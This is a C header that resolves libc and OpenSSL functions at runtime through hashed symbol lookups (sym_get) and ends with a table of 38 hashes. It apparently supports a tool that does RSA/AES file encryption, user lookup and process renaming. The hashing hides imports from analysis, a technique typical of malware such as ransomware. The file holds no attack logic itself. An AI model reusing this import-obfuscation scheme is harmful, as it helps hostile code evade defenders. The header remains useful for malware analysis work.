#define HASH_open 0xa9d7fbb51facc52d
#define rs_open ((int  (*)(const char *pathname, int flags, ...))sym_get(0xa9d7fbb51facc52d))
#define HASH_close 0xe4ce4fa99d9fc411
#define rs_close ((int  (*)(int fd))sym_get(0xe4ce4fa99d9fc411))
#define HASH_write 0xec80c1165c6e2009
#define rs_write ((ssize_t  (*)(int filedes, const void *buf, size_t nbytes))sym_get(0xec80c1165c6e2009))
#define HASH_read 0x80556406c1e22604
#define rs_read ((ssize_t  (*)(int fildes, void *buf, size_t nbyte))sym_get(0x80556406c1e22604))
#define HASH_fprintf 0x1866879e4269a7a8
#define rs_fprintf ((int  (*)(FILE * restrict stream, const char * restrict format, ...))sym_get(0x1866879e4269a7a8))
#define HASH_snprintf 0x587c2731956d240a
#define rs_snprintf ((int  (*)(char * restrict str, size_t size, const char * restrict format, ...))sym_get(0x587c2731956d240a))
#define HASH_getpwuid 0x3e6148baec7ff292
#define rs_getpwuid ((struct passwd * (*)(uid_t uid))sym_get(0x3e6148baec7ff292))
#define HASH_getuid 0xd1784e6f0d2623cc
#define rs_getuid ((uid_t  (*)(void))sym_get(0xd1784e6f0d2623cc))
#define HASH_BIO_new_mem_buf 0x8e1f45ec8b7cd4ea
#define rs_BIO_new_mem_buf ((BIO * (*)(void *buf, int len))sym_get(0x8e1f45ec8b7cd4ea))
#define HASH_malloc 0x9424183f49be4120
#define rs_malloc ((void * (*)(size_t size))sym_get(0x9424183f49be4120))
#define HASH_free 0x78376aa3aa1d6098
#define rs_free ((void  (*)(void *ptr))sym_get(0x78376aa3aa1d6098))
#define HASH_calloc 0x7e9576fb648be7f3
#define rs_calloc ((void * (*)(size_t n, size_t size))sym_get(0x7e9576fb648be7f3))
#define HASH_realloc 0xdba9a8fad7393453
#define rs_realloc ((void * (*)(void *ptr, size_t size))sym_get(0xdba9a8fad7393453))
#define HASH_PEM_read_bio_PUBKEY 0xb4918233515085f3
#define rs_PEM_read_bio_PUBKEY ((EVP_PKEY * (*)(BIO *bp, EVP_PKEY **x, void *cb, void *u))sym_get(0xb4918233515085f3))
#define HASH_i2d_PUBKEY 0x40a6d2d8223840c5
#define rs_i2d_PUBKEY ((int  (*)(const EVP_PKEY *a, unsigned char **pp))sym_get(0x40a6d2d8223840c5))
#define HASH_EVP_Q_digest 0x2ebabe20ba65db6a
#define rs_EVP_Q_digest ((int  (*)(void *libctx, const char *name, const char *propq, const void *data, size_t datalen, unsigned char *md, size_t *mdlen))sym_get(0x2ebabe20ba65db6a))
#define HASH_EVP_PKEY_CTX_new 0x5e36334015b52bfb
#define rs_EVP_PKEY_CTX_new ((EVP_PKEY_CTX * (*)(EVP_PKEY *pkey, void *e))sym_get(0x5e36334015b52bfb))
#define HASH_EVP_PKEY_CTX_free 0xdcb7f291fa99ef94
#define rs_EVP_PKEY_CTX_free ((void  (*)(EVP_PKEY_CTX *ctx))sym_get(0xdcb7f291fa99ef94))
#define HASH_EVP_PKEY_encrypt_init 0x4537d85c80c3710b
#define rs_EVP_PKEY_encrypt_init ((int  (*)(EVP_PKEY_CTX *ctx))sym_get(0x4537d85c80c3710b))
#define HASH_EVP_PKEY_encrypt 0x8eccc0a80da14d74
#define rs_EVP_PKEY_encrypt ((int  (*)(EVP_PKEY_CTX *ctx, unsigned char *out, size_t *outlen, const unsigned char *in, size_t inlen))sym_get(0x8eccc0a80da14d74))
#define HASH_EVP_PKEY_CTX_set_rsa_padding 0xe7f087ea1ce81b0a
#define rs_EVP_PKEY_CTX_set_rsa_padding ((int  (*)(EVP_PKEY_CTX *ctx, int pad))sym_get(0xe7f087ea1ce81b0a))
#define HASH_BIO_push 0xd3514dc02b74e669
#define rs_BIO_push ((BIO * (*)(BIO *b, BIO *next))sym_get(0xd3514dc02b74e669))
#define HASH_BIO_pop 0x7c7c2112e857116c
#define rs_BIO_pop ((BIO * (*)(BIO *b))sym_get(0x7c7c2112e857116c))
#define HASH_BIO_set_next 0xab69ac7604b15111
#define rs_BIO_set_next ((void  (*)(BIO *b, BIO *next))sym_get(0xab69ac7604b15111))
#define HASH_BIO_new_fd 0x173fb264b51f1674
#define rs_BIO_new_fd ((BIO * (*)(int fd, int close_flag))sym_get(0x173fb264b51f1674))
#define HASH_BIO_f_base64 0xf1909c3d50be3d40
#define rs_BIO_f_base64 ((const BIO_METHOD * (*)(void))sym_get(0xf1909c3d50be3d40))
#define HASH_BIO_new 0xc2452b8278db0e88
#define rs_BIO_new ((BIO *   (*)(const BIO_METHOD *type))sym_get(0xc2452b8278db0e88))
#define HASH_BIO_free 0xb9ec891335347a5b
#define rs_BIO_free ((int     (*)(BIO *a))sym_get(0xb9ec891335347a5b))
#define HASH_BIO_set_flags 0x18f8535d03f03d1e
#define rs_BIO_set_flags ((void  (*)(BIO *a, int flags))sym_get(0x18f8535d03f03d1e))
#define HASH_BIO_write 0x594f0aba82c44c93
#define rs_BIO_write ((int  (*)(BIO *b, const void *data, int dlen))sym_get(0x594f0aba82c44c93))
#define HASH_BIO_read 0xaf58ece88f6d3956
#define rs_BIO_read ((int  (*)(BIO *b, void *data, int dlen))sym_get(0xaf58ece88f6d3956))
#define HASH_BIO_ctrl 0x17ab2f6b7d2eda26
#define rs_BIO_ctrl ((long  (*)(BIO *bp, int cmd, long larg, void *parg))sym_get(0x17ab2f6b7d2eda26))
#define HASH_RAND_bytes 0x9fc7d7293ac04040
#define rs_RAND_bytes ((int  (*)(unsigned char *buf, int num))sym_get(0x9fc7d7293ac04040))
#define HASH_BIO_f_cipher 0xc9cb0d18122eeb6a
#define rs_BIO_f_cipher ((const BIO_METHOD * (*)(void))sym_get(0xc9cb0d18122eeb6a))
#define HASH_BIO_set_cipher 0xc123ebe72bbc9cb1
#define rs_BIO_set_cipher ((void  (*)(BIO *b, const EVP_CIPHER *cipher, unsigned char *key, unsigned char *iv, int enc))sym_get(0xc123ebe72bbc9cb1))
#define HASH_EVP_aes_256_gcm 0xece9cad496de0c9e
#define rs_EVP_aes_256_gcm ((const EVP_CIPHER * (*)(void))sym_get(0xece9cad496de0c9e))
#define HASH_EVP_aes_256_cbc 0x99b5a44827fc7ee8
#define rs_EVP_aes_256_cbc ((const EVP_CIPHER * (*)(void))sym_get(0x99b5a44827fc7ee8))
#define HASH_prctl 0xd1b4c31380bfd72
#define rs_prctl ((int  (*)(int op, ...))sym_get(0xd1b4c31380bfd72))


#ifdef DECLARE_SYMS
  const uint64_t find_hashes[] = {
	0xa9d7fbb51facc52d,
	0xe4ce4fa99d9fc411,
	0xec80c1165c6e2009,
	0x80556406c1e22604,
	0x1866879e4269a7a8,
	0x587c2731956d240a,
	0x3e6148baec7ff292,
	0xd1784e6f0d2623cc,
	0x8e1f45ec8b7cd4ea,
	0x9424183f49be4120,
	0x78376aa3aa1d6098,
	0x7e9576fb648be7f3,
	0xdba9a8fad7393453,
	0xb4918233515085f3,
	0x40a6d2d8223840c5,
	0x2ebabe20ba65db6a,
	0x5e36334015b52bfb,
	0xdcb7f291fa99ef94,
	0x4537d85c80c3710b,
	0x8eccc0a80da14d74,
	0xe7f087ea1ce81b0a,
	0xd3514dc02b74e669,
	0x7c7c2112e857116c,
	0xab69ac7604b15111,
	0x173fb264b51f1674,
	0xf1909c3d50be3d40,
	0xc2452b8278db0e88,
	0xb9ec891335347a5b,
	0x18f8535d03f03d1e,
	0x594f0aba82c44c93,
	0xaf58ece88f6d3956,
	0x17ab2f6b7d2eda26,
	0x9fc7d7293ac04040,
	0xc9cb0d18122eeb6a,
	0xc123ebe72bbc9cb1,
	0xece9cad496de0c9e,
	0x99b5a44827fc7ee8,
	0xd1b4c31380bfd72,
};
#define BUCKET_BITS 6
#define NUM_SYMS 38
#endif
